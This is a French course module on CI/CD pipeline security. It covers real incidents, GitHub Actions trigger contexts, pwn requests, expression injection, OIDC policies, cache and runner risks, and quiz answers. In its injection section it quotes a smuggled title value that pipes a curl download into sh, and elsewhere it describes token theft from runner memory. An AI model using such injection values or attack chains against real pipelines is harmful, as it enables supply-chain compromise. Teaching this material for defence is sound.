# Module 4 : Sécurité de la CI/CD et du build

<!-- ESSENTIEL:DEBUT -->
## 1. Le problème

La CI/CD est l'endroit où du code non fiable rencontre des identités de confiance. Une contribution, une dépendance ou une action tierce y côtoie des jetons de publication, des rôles cloud et un cache partagé. Compromettre ce point de passage permet de diffuser un artefact malveillant signé et approuvé à tous les consommateurs : c'est le point de levier maximal, et c'est pourquoi les incidents récents visent le pipeline autant que le code.

## 2. L'intuition

> **À retenir**
> - Un tag est mutable, un cache est exécutable et un runner auto-hébergé est un serveur : épinglez par SHA, compartimentez les contextes et isolez les runners.
> - Séparez PR, build, publication et déploiement ; n'exécutez jamais de code de fourche dans un job privilégié.
> - Permissions vides par défaut, entrées passées par `env:`, environnements approuvés et OIDC à politique étroite.
> - Construisez une fois, scannez avant publication, signez et attestez le digest, puis promeuvez sans reconstruire.
> - Une provenance valide ne prouve pas un build sain : détectez les changements de workflow, d'identité et de publication.

## 3. La construction mentale

![Carte du chapitre : Module 4 : Sécurité de la CI/CD et du build](assets/parcours/03-cicd.svg)

**Chemin de construction** — suivez ces étapes, puis revenez sur chaque mécanisme ci-dessous.

- **Pourquoi le pipeline est la cible principale**
- **Le modèle d'exécution et les frontières de confiance**
- **OWASP Top 10 CI/CD et anatomie d'un workflow durci**
- **Audit express, transposition et runners**
- **Détecter et répondre aux compromissions du pipeline**

## 4. Le mécanisme réel

### Pourquoi le pipeline est la cible principale

Trois incidents récents illustrent trois mécanismes complémentaires. En mars 2025, l'action `tj-actions/changed-files` voit ses tags Git réécrits vers un commit malveillant : des milliers de dépôts exécutent le code piégé, qui affiche des secrets dans les logs du runner. Leçon : **un tag Git est mutable**, il n'est pas une identité immuable. En mars 2026, l'incident TeamPCP réécrit 76 des 77 tags de `trivy-action` et tous ceux de `setup-trivy`, ainsi que les images Docker Hub de l'éditeur, après compromission de sa chaîne de publication ; un seul jeton éditeur devient une compromission multi-écosystèmes, suivie sous CVE-2026-33634. En mai 2026, Mini Shai-Hulud combine un `pull_request_target` exécutant du code de fourche, un cache npm empoisonné, la lecture de jetons OIDC dans la mémoire du runner et une publication via le trusted publishing légitime : 84 versions malveillantes sur 42 paquets TanStack, puis 639 versions sur 323 paquets AntV. En juillet 2026, AsyncAPI montre une variante où la provenance est valide mais où la charge utile est téléchargée à l'exécution depuis IPFS.

Le schéma est presque toujours le même : un dépôt accepte une contribution, un workflow en exécute automatiquement une partie, et cette exécution trouve dans le job des jetons, des secrets ou un accès réseau. L'attaquant n'a pas besoin de compromettre GitHub ou le registre ; il lui suffit d'entrer dans une étape que la plateforme considère comme interne. Un `Makefile` ou un script de build modifié dans une PR devient dangereux si le job de release l'appelle après avoir obtenu un jeton OIDC. Un cache n'est pas une donnée passive : il est restauré dans l'espace de travail et peut contenir des binaires ou des modules natifs chargés par le build suivant.

La leçon centrale de 2026 est qu'une **provenance valide** prouve seulement qu'un artefact a été construit par un workflow donné, pas que ce workflow était sain. Si du code non fiable s'exécute dans le workflow de confiance ou si son cache est piégé, l'attestation reste parfaitement valide et l'artefact est malveillant. La confiance doit donc porter sur toute la chaîne d'exécution : code de workflow, actions, cache, runner, dépendances et identités.

### Le modèle d'exécution et les frontières de confiance

Comprendre les événements déclencheurs est indispensable, car ils déterminent le contexte, les permissions et l'exposition des secrets.

| Déclencheur | Contexte et risque principal |
|---|---|
| `pull_request` depuis une fourche | Code de la PR, jeton en lecture seule, pas de secrets : sûr pour compiler et tester |
| `pull_request` sur branche interne | Secrets possibles selon la configuration : protégez les branches et limitez les permissions |
| `pull_request_target` | Contexte du dépôt de base, jetons et secrets disponibles : un checkout de la PR exécute du code hostile avec privilèges |
| `workflow_run` | Contexte de la branche par défaut ; les artefacts précédents doivent être traités comme non fiables |
| `push` de tag, `workflow_dispatch`, `schedule` | Bon déclencheur de release s'il est protégé par règles et environnement |
| `issue_comment` | Contexte privilégié : ne jamais exécuter une commande contenue dans un commentaire |

Le couple `pull_request_target` plus checkout du code de la PR est la racine du **pwn request**. Même sans checkout, un `npm install` ou un `pip install` dans ce contexte peut exécuter un script de la PR. L'autre mécanisme majeur est l'**injection d'expression** : GitHub évalue `${{ ... }}` avant de transmettre le script au shell, donc un titre de PR, un nom de branche ou un message de commit contenant des métacaractères devient du code shell. La correction n'est pas un filtre regex mais l'absence d'évaluation : passer la valeur par `env:` et la citer en variable shell, ou mieux, ne pas l'utiliser dans une commande. Le nom de l'événement ne garantit pas la confiance de l'acteur : un commentaire ou un déclenchement manuel peut venir d'un compte compromis, d'où l'importance des environnements approuvés.

Le **`GITHUB_TOKEN`** est un jeton éphémère limité au dépôt, dont les permissions découlent des réglages du dépôt puis du bloc `permissions`. Écrivez `permissions: {}` au niveau du workflow et n'ouvrez que le nécessaire par job. Pour le cloud, le runner demande un **jeton OIDC** signé ; la politique de confiance examine l'émetteur, l'audience, le `sub`, le dépôt et son identifiant numérique, la référence, l'environnement et éventuellement `job_workflow_ref`. Une condition sur `repo:acme/*` sans environnement laisse n'importe quelle branche assumer le rôle de production.

Trois ressources méritent une défiance particulière. Le **cache** peut contenir des modules compilés ou des binaires : un cache écrit par une PR non fiable et restauré par la release est un vecteur d'exécution. Les **artefacts** téléchargés par un workflow privilégié, via `workflow_run` ou `download-artifact`, sont des entrées non fiables à vérifier ou à reconstruire. Les **runners** auto-hébergés deviennent des serveurs persistants avec secrets, accès réseau interne et parfois socket Docker ; les runners hébergés éphémères sont préférables, et les runners de PR doivent être séparés de ceux de release. Enfin, épinglez les actions et workflows réutilisables par **SHA complet**, car un tag peut être déplacé.

### OWASP Top 10 CI/CD et anatomie d'un workflow durci

La grille **OWASP Top 10 CI/CD** relie un constat à un scénario d'exploitation. CICD-SEC-1 couvre le contrôle de flux insuffisant, modifier un workflow et déclencher une release ; SEC-2 la gestion des identités ; SEC-3 l'abus de la chaîne de dépendances ; SEC-4 l'empoisonnement du pipeline ; SEC-5 le contrôle d'accès insuffisant basé sur le pipeline ; SEC-6 l'hygiène des identifiants ; SEC-7 la configuration système non sûre ; SEC-8 les services tiers non gouvernés ; SEC-9 l'intégrité des artefacts non vérifiée ; SEC-10 le manque de journalisation et de visibilité. Classez les constats par amplification : un défaut qui donne accès à une identité de publication ou qui exécute du code dans le job de confiance passe avant une faiblesse de logs, même plus facile à corriger.

Un workflow défendable applique une douzaine de règles. Permissions vides par défaut et explicites par job ; actions et workflows épinglés par SHA ; déclencheurs de release maîtrisés et protégés par un environnement avec relecteurs ; aucun code de fourche avec privilèges ; cache isolé entre contextes ; entrées non fiables passées par `env:` et citées ; `persist-credentials: false` au checkout sauf besoin explicite ; environnements protégés pour la publication ; séparation des responsabilités entre build, signature et déploiement ; artefacts référencés par digest, signés et attestés avec SBOM ; runners éphémères et isolés ; alertes sur les changements critiques de configuration, de collaborateurs et d'échecs OIDC.

En pratique, séparez un job `build` sans droit de publication (il construit, scanne avant tout push et exporte l'artefact) d'un job `publish` qui ne réexécute pas le code de build, charge l'artefact, le pousse et récupère le digest calculé par le registre. Le job de publication reçoit `packages: write`, `id-token: write` et `attestations: write`, mais aucune permission de contenu superflue. La signature keyless et l'attestation de provenance doivent porter sur le **digest**, jamais sur le tag. Attention toutefois : un `image.tar` intermédiaire reste une donnée modifiable ; en production, préférez un registre intermédiaire avec politique d'admission ou une plateforme de build isolée de niveau SLSA L3.

Le modèle **construire une fois, promouvoir par digest** découle de cette logique. On construit un artefact unique, on le teste et le scanne, on le signe, puis on le promeut de staging à production en ne changeant que le pointeur vers le même digest. Reconstruire pour chaque environnement réintroduit des dépendances non maîtrisées et casse la traçabilité. Un test négatif (signer avec un autre workflow ou vérifier un tag déplacé) doit échouer ; conservez la sortie de ce test dans le dossier de preuves du pipeline pour démontrer que le contrôle est réellement exercé.

### Audit express, transposition et runners

Un audit express d'un workflow tient en quinze minutes si l'on suit le risque plutôt que l'ordre des lignes. Cartographiez d'abord les déclencheurs et les permissions, puis ouvrez les jobs qui détiennent `id-token: write`, `packages: write`, `contents: write` ou accèdent à un environnement protégé. Demandez ce qu'un attaquant contrôlant une entrée de ce job pourrait faire avec ces droits. Cherchez ensuite les flux : code de PR vers un checkout, cache vers un job de release, artefact vers une publication, expression vers un shell. Passez enfin la checklist transverse : permissions minimales, pins SHA, déclencheur de release protégé, absence de `pull_request_target` dangereux, expressions non fiables hors des blocs `run`, cache compartimenté, secrets absents des PR de fourche, artefacts par digest, runners isolés, alertes critiques et logs sans secret.

Les mêmes contrôles se transposent à GitLab CI et Jenkins. Côté GitLab, utilisez les règles et environnements protégés, l'allowlist du `CI_JOB_TOKEN`, les jetons OIDC `id_tokens`, des `include` épinglés et des runners éphémères non privilégiés. Côté Jenkins, isolez les agents, appliquez un RBAC par dossiers, épinglez les plugins, utilisez des conteneurs d'agents éphémères sans socket hôte et ne construisez jamais une PR non fiable sur un agent porteur de secrets. Le piège commun est le runner auto-hébergé « pratique » installé sur un serveur mutualisé avec compte privilégié, socket Docker, identifiants cloud et cache persistant : c'est un point de compromission de production. Si vous devez l'utiliser, dédiez la machine, rendez-la éphémère, filtrez la sortie réseau, supprimez les secrets longue durée et séparez strictement PR et release.

### Détecter et répondre aux compromissions du pipeline

Un pipeline durci sans détection reste aveugle à une compromission en cours. Alimentez le SIEM avec les journaux d'audit de l'organisation et de la plateforme, et mettez en place cinq alertes prioritaires : modification d'un fichier de workflow dans un dépôt de production, changement des protections, règles de branche, environnements, relecteurs, activation de `write-all`, changement d'identité ou de collaborateur avec écriture, anomalie OIDC comme un pic d'échecs d'assomption ou un succès depuis un contexte inattendu, et publication hors du workflow ou de la fenêtre de tag habituelle. Ajoutez un signal sur l'enregistrement d'un runner auto-hébergé et sur les téléchargements d'artefacts entre workflows.

En réponse, révoquez d'abord les identités impliquées (jetons, sessions cloud, PAT, trusted publishing), isolez le runner suspect, puis analysez les journaux d'exécution et les artefacts publiés. Conservez les preuves avant de nettoyer l'environnement, et vérifiez les versions publiées pendant la fenêtre d'exposition. La leçon des incidents 2025-2026 est qu'une signature ou une provenance valide ne dispense pas d'enquêter sur le contenu et sur le pipeline qui l'a produite.

## 5. L'application

**Objectifs du chapitre**

- Expliquer le modèle d'exécution d'un pipeline (événements, contextes, jetons, caches, runners) et pourquoi c'est une zone de confiance à part entière.
- Décrire les chaînes d'attaque réelles : *pwn request*, empoisonnement de cache, injection d'expression, réécriture de tags, vol de jeton OIDC, publication via trusted publishing détourné.
- Durcir un workflow GitHub Actions et transposer les mêmes contrôles à GitLab CI et Jenkins.
- Séparer PR non fiable, build, publication et déploiement ; construire une fois et promouvoir par digest.
- Produire et **vérifier** signatures, attestations de provenance et SBOM, y compris face à une provenance valide d'un build compromis.
- Auditer un pipeline existant en moins de 30 minutes et écrire un workflow de release défendable.

**Mise en pratique guidée**

- **4.6 TP 4 : Durcir un pipeline compromettable** — Expliquer le modèle d'exécution d'un pipeline (événements, contextes, jetons, caches, runners) et pourquoi c'est une zone de confiance à part entière.
  - Étapes : Étape 1 : Cartographier la compromission (20 min) · Étape 2 : Analyse statique (optionnelle, 15 min) · Étape 3 : Réécrire en deux workflows (45 min) · Étape 4 : Simuler l'injection de titre et prouver la correction (20 min)

## 6. La vérification

1. Pourquoi un tag d'action `@v4` est-il dangereux, même chez un éditeur réputé ?
2. Quelle est la différence de privilèges entre `pull_request` venu d'un fork et `pull_request_target` ?
3. Expliquez le rôle de `permissions: {}` et pourquoi il ne suffit pas à sécuriser un workflow.
4. Qu'est-ce qu'une « pwn request » ? Donnez deux variantes autres que `pull_request_target` + `checkout`.
5. Pourquoi un cache partagé entre PR et release peut-il être un vecteur d'exécution ?
6. À quoi sert `job_workflow_ref` dans une politique OIDC, et pourquoi le `sub` immuable change-t-il la gestion des dépôts ?
7. Pourquoi une attestation de provenance valide ne garantit-elle pas que l'artefact est sain ? Que faut-il vérifier en plus ?
8. Pourquoi séparer le job de build du job de publication, et quelle précaution prendre avec l'artefact qui les relie ?

<details>
<summary>Réponses</summary>

1. Un tag est une référence mutable : son propriétaire (ou un attaquant ayant compromis le dépôt ou le jeton de publication) peut le déplacer vers un autre commit.
    - Seul un SHA complet, ou un lockfile vérifié, fige le code exécuté.

2. `pull_request` de fork s'exécute sans secrets et avec un jeton en lecture seule :
    - `pull_request_target` s'exécute dans le contexte du dépôt de base, avec accès aux secrets et à un jeton potentiellement en écriture, tout en permettant de référencer le code de la PR.

3. Il supprime les permissions par défaut du jeton.
    - Il ne suffit pas car il ne contrôle ni les actions tierces, ni le code exécuté, ni les événements, ni les runners, ni les caches, ni les secrets d'environnement.

4. Une PR ou un événement non fiable conduit à exécuter du code attaquant dans un contexte privilégié.
    - Variantes : `workflow_run` qui télécharge et exécute un artefact de PR
    - `issue_comment` qui exécute le contenu d'un commentaire
    - `pull_request_target` qui installe les dépendances de la PR sans checkout explicite
    - Script de build modifié par la PR appelé par la release.

5. Parce que le contenu du cache est réinjecté dans le job de confiance (modules, binaires, fichiers de config) et peut être exécuté ou chargé sans vérification.
    - Le cache doit être traité comme une entrée non fiable.

6. `job_workflow_ref` restreint l'usage du rôle aux workflows d'un dépôt central, ce qui empêche un autre workflow ou dépôt d'assumer le rôle.
    - Le `sub` immuable (identifiants numériques du propriétaire et du dépôt) empêche qu'un renommage ou transfert de dépôt réutilise une politique existante
    - Il faut mettre à jour les politiques et vérifier le format pour les dépôts anciens.

7. Parce que l'attestation prouve l'origine (workflow, commit, inputs) mais pas l'absence de code malveillant dans les entrées : dépendances compromises, cache empoisonné, script de build détourné produisent une attestation valide.
    - Il faut vérifier le contenu (SBOM, scan, revue du diff), la politique du workflow et l'identité du signataire.

8. Pour que le code de build non fiable n'ait pas accès aux identités de publication et que le job de publication n'exécute pas de code arbitraire.
    - L'artefact qui les relie reste une donnée non fiable : scannez-le avant publication, transportez-le dans une frontière de confiance, référencez-le par digest et vérifiez sa signature/provenance.


> **À retenir**
> - La CI/CD est une **zone de confiance à part entière**, avec ses propres actifs et frontières.
> - **Rien de mutable** : ni tags d'actions, ni tags d'images promus, ni caches partagés, ni expressions non fiables dans le shell.
> - Séparez **PR / build / publication / déploiement** : chaque étape ne reçoit que les identités dont elle a besoin.
> - La signature et la provenance ne valent que si le **workflow qui les produit est sain** et si le consommateur les **vérifie**.

</details>
<!-- ESSENTIEL:FIN -->

<!-- DETAIL:DEBUT -->
> **Objectifs**
>
> - Expliquer le modèle d'exécution d'un pipeline (événements, contextes, jetons, caches, runners) et pourquoi c'est une zone de confiance à part entière.
> - Décrire les chaînes d'attaque réelles : *pwn request*, empoisonnement de cache, injection d'expression, réécriture de tags, vol de jeton OIDC, publication via trusted publishing détourné.
> - Durcir un workflow GitHub Actions et transposer les mêmes contrôles à GitLab CI et Jenkins.
> - Séparer PR non fiable, build, publication et déploiement ; construire une fois et promouvoir par digest.
> - Produire et **vérifier** signatures, attestations de provenance et SBOM, y compris face à une provenance valide d'un build compromis.
> - Auditer un pipeline existant en moins de 30 minutes et écrire un workflow de release défendable.

**Durée** : 4 h · **Prérequis** : Modules 1-3 · **TP associé** : TP 4.

## 4.0 Comprendre les concepts

> **Prérequis et vocabulaire**
>
> **Ce qu'il faut déjà maîtriser** : modules 1 à 3, Git (branche, PR, fork, merge), GitHub Actions ou équivalent (workflow, job, step, runner, secret, cache, artefact), conteneurs et registres, OIDC et signatures.
>
> | Terme | Définition précise | Piège / confusion fréquente |
> |---|---|---|
> | **Zone de confiance CI/CD** | Environnement où du code non fiable côtoie des identités, secrets, réseau et cache privilégiés | Le runner est souvent plus puissant que le poste du développeur |
> | **Événement déclencheur** | Cause d'exécution (`pull_request`, `pull_request_target`, `workflow_run`, `push`, `issue_comment`…) | Le contexte et les permissions diffèrent radicalement selon l'événement |
> | **`pull_request` vs `pull_request_target`** | PR standard (contexte restreint) / exécution dans le contexte de la base, avec secrets et `GITHUB_TOKEN` élargi | Faire un checkout du code de la PR dans `pull_request_target` = exécuter du code non fiable avec privilèges |
> | **Pwn request** | Exploiter un workflow privilégié qui checkout/exécute une PR non fiable | Toujours vérifier l'événement, le `ref` checkouté et les permissions |
> | **Injection d'expression (`${{ }}`)** | Substitution de valeurs non fiables (titre d'issue, branche, PR) dans un script avant le shell | Le contenu devient du code shell ; passez par `env:` et des variables entre guillemets |
> | **Permissions (`permissions:`)** | Droits du `GITHUB_TOKEN` par workflow/job (`contents: read`, etc.) | Par défaut historique, le jeton peut être très large ; déclarez `read-all` puis élargissez au minimum |
> | **`GITHUB_TOKEN`** | Jeton éphémère émis pour le job | Peut écrire au dépôt/aux packages selon permissions ; un `pull_request_target` mal réglé l'expose |
> | **OIDC de confiance cloud** | Le workflow échange son identité CI contre des identifiants cloud temporaires | La condition de confiance doit lier dépôt, branche, environnement et audience |
> | **Runner hébergé / auto-hébergé** | Machine fournie par la plateforme / machine que vous entretenez | Un runner auto-hébergé sur un réseau interne est une cible de choix et peut persister entre jobs |
> | **Cache / artefact** | Données réutilisées entre jobs/runs | Empoisonnables : un cache partagé entre PR non fiables et release peut injecter du contenu |
> | **Attaque d'artefact / cache poisoning** | Faire consommer un artefact ou cache modifié par un job privilégié | Clés de cache prévisibles, écriture par des PR, restauration sans vérification |
> | **Épinglage par digest / SHA** | Référencer une action ou image par son hash immuable | Un tag (`@v4`) est mutable ; vérifiez aussi la provenance de l'action |
> | **Build once, promote by digest** | Construire un artefact unique, le signer, puis le promouvoir d'environnement en environnement | Reconstruire à chaque environnement change le contenu et casse les preuves |
> | **SLSA / provenance** | Niveau de garantie et attestation décrivant build, source, builder et entrées | Une signature valide ne prouve pas un build sain si le pipeline est compromis |
> | **Environnement protégé / approbation** | Porte de déploiement avec règles, reviewers et secrets dédiés | Une approbation sans revue réelle donne une fausse assurance |
> | **Reusable workflow / composite action** | Factorisation du pipeline | Une action tierce non épinglée ou un workflow réutilisable mal paramétré hérite des privilèges de l'appelant |
>
> **Analogie de départ** : le pipeline est une chaîne de montage. Les PR sont des colis reçus de l'extérieur ; les secrets et l'OIDC sont les clés de l'usine ; le cache est l'entrepôt commun. La règle est simple : ne jamais mettre un colis non contrôlé dans la salle des clés. Le *build once* est le scellé unique posé à la sortie de l'usine, vérifié à chaque porte suivante.
>
> **Lecture pas à pas d'un workflow** : 1) quels déclencheurs ? 2) quelles permissions par défaut et par job ? 3) le job privilégié exécute-t-il du code ou des valeurs issues de la PR ? 4) quelles actions/outils sont épinglés par SHA ? 5) où vont les secrets et le jeton OIDC ? 6) le cache/artefact est-il empoisonnable ? 7) le checkout vise-t-il un ref sûr ? 8) qui peut déclencher le déploiement et quelles preuves sont conservées ?

La CI/CD est une **zone de confiance** : du code peut y être exécuté automatiquement avec des identités de publication, des secrets, un accès réseau et un cache partagé. Un attaquant n'a pas besoin de compromettre GitHub ou le registre : il suffit qu'une contribution non fiable (PR, issue, dépendance) rencontre une identité privilégiée dans le même job. Comprendre les **événements** (`pull_request`, `pull_request_target`, `workflow_run`, `push`, `issue_comment`) et les permissions associées est donc essentiel : `pull_request_target` s'exécute dans le contexte du dépôt de base, et un `checkout` du code de la PR transforme ce contexte privilégié en exécution de code non fiable.

Les mécanismes d'attaque classiques sont le **pwn request**, l'**injection d'expression** (une expression `${{ ... }}` est substituée dans le script avant le shell), l'empoisonnement de **cache** ou d'artefacts, la réécriture de tags d'actions, le vol de jeton OIDC dans la mémoire du runner et l'abus d'un canal de publication légitime. Les défenses sont architecturales : permissions minimales, séparation des jobs non fiables et privilégiés, pas de secrets dans les jobs de PR, épinglage des actions par digest, runners isolés, sorties validées.

Le principe **build once, promote by digest** réduit la surface : on construit un artefact unique, on le signe et on le promeut sans reconstruire à chaque environnement. Les **SBOM**, la **provenance** (SLSA), les signatures et les attestations permettent de vérifier ce qui a été construit, par qui et comment, mais une signature valide ne rend pas un build sain si le pipeline est compromis. Le module entraîne à auditer un pipeline et à écrire un workflow de release défendable.

## 4.1 Pourquoi la CI/CD est devenue la cible principale

La CI/CD concentre tout ce qu'un attaquant recherche : du code exécuté automatiquement, des identités à privilèges (publication de paquets, poussée d'images, rôles cloud, déploiement en production), de la connectivité réseau, et souvent une segmentation faible entre « PR » et « release ». Compromettre un runner ou un jeton de publication permet de diffuser du code malveillant **signé et approuvé** à tous les consommateurs : c'est le point de levier maximal.

Trois incidents récents montrent trois motifs complémentaires.

### Mars 2025 : tj-actions : les tags sont mutables

`tj-actions/changed-files`, action très populaire, voit ses tags réécrits vers un commit malveillant. Le code détourne les commandes exécutées dans les workflows consommateurs pour afficher des secrets dans les logs du runner. Des milliers de dépôts sont exposés. Leçon : **un tag Git n'est pas une identité immuable**. `@v4` peut pointer aujourd'hui sur un code sain et demain sur autre chose.

### Mars 2026 : TeamPCP : la chaîne d'outils devient le vecteur

TeamPCP réécrit **76 des 77 tags** de `trivy-action` et tous ceux de `setup-trivy`, en plus des images Docker Hub de l'éditeur, après compromission de la chaîne de publication. Les identifiants récoltés permettent de publier LiteLLM 1.82.7 et 1.82.8, Telnyx SDK, puis de compromettre des actions Checkmarx (KICS). L'incident est suivi sous **CVE-2026-33634, CVSS 9,4**. Un seul jeton ou accès éditeur devient une compromission multi-écosystèmes : npm, PyPI, images, actions.

### Mai 2026 : Mini Shai-Hulud : le workflow de confiance exécute l'attaquant

Sur TanStack, un `pull_request_target` exécute du code de fork. Le code empoisonne le cache du gestionnaire de paquets ; le workflow de release restaure ce cache. Le binaire malveillant lit les jetons OIDC dans la mémoire du processus runner (`/proc/<pid>/mem`) (le jeton est éphémère, mais valide pendant la fenêtre d'exploitation) puis publie via le **trusted publishing npm légitime** du projet. Bilan : **84 versions malveillantes sur 42 paquets TanStack** (CVE-2026-45321). La vague touche ensuite UiPath, Mistral, guardrails-ai, puis AntV (**639 versions, 323 paquets**). Le 14 juillet 2026, un nouvel incident AsyncAPI montre une variante : **provenance valide** mais charge utile stockée sur IPFS et téléchargée à l'exécution. Le 21 octobre 2026, LiteLLM 1.107.0 illustre encore la réutilisation d'un canal de publication officiel.

Derrière ces histoires, le mécanisme est presque toujours le même : le pipeline est le seul endroit où du code non fiable rencontre des identités de confiance. Un dépôt accepte une contribution (PR, issue, branche), un workflow exécute automatiquement une partie de ce contenu, et ce contenu trouve dans l'environnement du job des jetons, des secrets ou un accès réseau. L'attaquant n'a pas besoin de compromettre GitHub ni le registre : il lui suffit de faire entrer son code dans une étape que la plateforme considère comme interne. C'est pourquoi la question centrale n'est pas « ce workflow est-il correct ? » mais « quelles données et quel code entrent dans ce job, et avec quels droits sortent-ils ? ». Par exemple, une PR qui modifie un `Makefile` ou un script de build peut sembler inoffensive ; si le workflow de release l'appelle après avoir obtenu un jeton OIDC, le jeton est déjà dans l'environnement au moment où le script s'exécute. De même, un cache n'est pas un fichier passif : il est restauré dans le répertoire de travail et peut contenir des modules natifs, des binaires ou des configurations chargés par le build suivant. La défense consiste à réduire les croisements : du code non fiable ne doit jamais partager un job, un cache ou une identité avec une opération privilégiée.

> **Risque 2026 : leçon centrale**
> Une **provenance valide** prouve qu'un artefact a été construit par un workflow donné, pas que ce workflow était sain. Si du code non fiable s'exécute dans le workflow de confiance, ou si son cache est empoisonné, l'artefact porte une attestation parfaitement valide tout en étant malveillant. La confiance doit porter sur **toute la chaîne d'exécution** : code de workflow, actions, cache, runner, dépendances, et identités.

## 4.2 Le modèle d'exécution de GitHub Actions

Comprendre ce modèle est indispensable pour raisonner sur les privilèges. Un workflow comporte des **événements** déclencheurs, des **jobs** (chacun sur un runner), des **steps** (actions ou commandes shell), un **contexte** d'expressions `${{ }}` et un **jeton** `GITHUB_TOKEN` généré pour l'exécution.

### Événements et contexte de confiance

| Déclencheur | Contexte | Code exécuté | `GITHUB_TOKEN` | Secrets | Point d'attention |
|---|---|---|---|---|---|
| `pull_request` (fork) | Branche de base pour le workflow, PR en lecture | Code de la PR | Lecture seule, pas de secrets | Non | Sûr pour compiler et tester, sans publication |
| `pull_request` (branche interne) | Dépôt, secrets disponibles selon réglages | Code de la PR | Peut être en écriture selon la config | Oui | Protégez les branches et limitez les permissions |
| `pull_request_target` | **Branche de base**, contexte du dépôt de base | Le workflow de base ; si vous faites `checkout` du head de PR, vous exécutez du code non fiable | **Écriture** (selon config) | **Oui** | Ne jamais faire `checkout` de la PR puis exécuter du code |
| `workflow_run` | Branche par défaut | Le workflow de la branche par défaut ; il peut télécharger des artefacts de l'exécution précédente | Écriture possible | Oui | Traitez les artefacts et sorties comme non fiables |
| `push` de tag, `workflow_dispatch`, `schedule` | Référence poussée | Code du dépôt | Selon permissions | Oui | Excellent déclencheur de release s'il est protégé |
| `issue_comment`, `pull_request_review_comment` | Dépôt de base | Le workflow de base (souvent par un mainteneur) | Écriture possible | Oui | Ne jamais exécuter une commande contenue dans le commentaire |

Le couple `pull_request_target` + `checkout` du head de la PR est la racine du **pwn request**. Le workflow s'exécute dans le dépôt de base avec les secrets et le jeton d'écriture, mais exécute les scripts de la PR (scripts de build, `postinstall`, `Makefile`, code de test). Même sans `checkout`, un `npm install` ou un `pip install` dans un `pull_request_target` peut exécuter du code de la PR si des fichiers sont récupérés.

L'autre mécanisme à maîtriser est l'**injection d'expression**. GitHub évalue les `${{ ... }}` avant de transmettre le script au shell ; le résultat est collé dans le texte du script, puis le shell l'interprète. Une expression comme `${{ github.event.pull_request.title }}` n'est donc pas une variable shell : c'est une substitution de texte. Un titre contenant `"; curl ... | sh; #` casse la commande prévue et en exécute une autre, avec les privilèges du job. Le titre n'est qu'un exemple : nom de branche, message de commit, corps d'issue, nom de dépôt ou sortie d'une étape précédente peuvent contenir des métacaractères. La correction ne consiste pas à « filtrer » la chaîne avec une regex, mais à éviter l'évaluation : passez la valeur par `env:` et utilisez une variable shell citée (`"$PR_TITLE"`), ou mieux, ne l'utilisez pas dans une commande shell. Attention aussi aux expressions dans `with:` d'une action : selon l'action, la valeur peut finir dans un script ou une URL ; traitez les entrées non fiables comme des données même hors `run:`. Enfin, les événements ne portent pas seulement un nom : ils déterminent le contexte disponible (`github.event.*`), l'identité qui déclenche (`github.actor`, qui n'est pas nécessairement un humain approuvé) et le jeton accordé. Un workflow déclenché par `issue_comment` ou `workflow_dispatch` peut être lancé par un compte compromis ou par un tiers autorisé ; la protection vient des règles d'approbation et du périmètre des permissions, pas du nom de l'événement.

### Identités : `GITHUB_TOKEN` et OIDC

Le `GITHUB_TOKEN` est un jeton éphémère limité au dépôt, dont les permissions sont calculées à partir des réglages du dépôt/organisation puis restreintes par le bloc `permissions` du workflow et du job. Par défaut, le comportement varie : ne vous y fiez pas, écrivez `permissions: {}` au niveau du workflow et n'accordez que le nécessaire au job.

Pour accéder à un cloud ou à un registre sans clé longue durée, le runner demande un **jeton OIDC** au fournisseur. Le jeton est un JWT signé, avec une audience, une durée courte, et des *claims* :

| Claim | Exemple | Usage dans une politique de confiance |
|---|---|---|
| `iss` | `https://token.actions.githubusercontent.com` | Vérifier l'émetteur |
| `aud` | `sts.amazonaws.com` | Vérifier le destinataire |
| `sub` | `repo:acme@123456/app@456789:environment:production` | Restreindre dépôt, propriétaire et environnement |
| `repository` | `acme/app` | Vérifier le nom logique |
| `repository_id` | `456789` | Vérifier l'identité numérique (non renommable) |
| `ref` | `refs/tags/v1.4.2` | Restreindre branches/tags |
| `environment` | `production` | Imposer un environnement protégé |
| `job_workflow_ref` | `acme/.github/.github/workflows/release.yml@refs/tags/v1` | **Limiter aux workflows centraux** |
| `workflow_ref` | `acme/app/.github/workflows/release.yml@refs/tags/v1` | Restreindre au workflow appelé |

Depuis le **15 juillet 2026**, pour les dépôts créés après cette date, GitHub a rendu les claims `sub` **immuables** en incluant les identifiants numériques du propriétaire et du dépôt : `repo:acme@123456/app@456789:environment:production`. Un renommage ou un transfert de dépôt ne permet donc plus de réutiliser une politique de confiance existante. Les dépôts antérieurs conservent l'ancien format tant qu'ils ne sont pas migrés : **vérifiez le format accepté par chaque politique** et préférez `sub` avec identifiants ou conditions sur `job_workflow_ref` + `repository_id`.

> **Piège**
> Une politique OIDC qui accepte `repo:acme/*` et `aud` sans condition d'environnement permet à **n'importe quel dépôt et n'importe quelle branche** d'acme d'assumer le rôle de production. Écrivez la politique la plus étroite possible : dépôt exact, environnement, et idéalement `job_workflow_ref` pour n'autoriser que le workflow central de release.

### Cache, artefacts et runners

- **Cache** : le cache n'est pas une donnée de confiance. Il peut contenir des modules compilés, des binaires, des fichiers de configuration. Un cache écrit par un workflow non fiable et restauré par un workflow de confiance est un vecteur d'exécution (Mini Shai-Hulud). Isolez les clés et les périmètres, désactivez le cache dans les contextes non fiables, ou n'utilisez que des caches reconstruits à partir de sources vérifiées.
- **Artefacts** : un artefact téléchargé par un workflow privilégié (via `workflow_run` ou `download-artifact`) doit être considéré comme non fiable. Vérifiez son origine, préférez une reconstruction depuis une source vérifiée, ou signez/attestez l'artefact dans une frontière de confiance claire.
- **Runners** : les runners hébergés sont éphémères. Les runners auto-hébergés sont pratiques mais deviennent des serveurs persistants avec les secrets des jobs, l'accès au réseau interne et éventuellement le socket Docker. Un runner partagé entre PR et release est un point de compromission de production.

### Actions, tags et verrouillage

Une action tierce est du code exécuté dans votre job. Les protections de 2026 :

- **Épinglage par SHA complet** : `uses: owner/action@<sha de 40 caractères> # vX.Y.Z`. Le SHA ne peut pas être déplacé. Mettez à jour via un outil (Dependabot, Renovate, mise à jour automatisée) et revoyez le diff.
- **`actions.lock` et politique « Require lockfile »** : GitHub propose un fichier de verrouillage des dépendances d'actions, généré et mis à jour par outillage, que l'organisation peut exiger. Il couvre les actions et leurs dépendances transitives, vérifie l'identité du dépôt source à l'exécution et protège contre les tags réécrits et les *impostor commits*. Il **ne remplace pas** l'épinglage SHA des **reusable workflows** (`jobs.<id>.uses`), qui doit rester sur SHA.
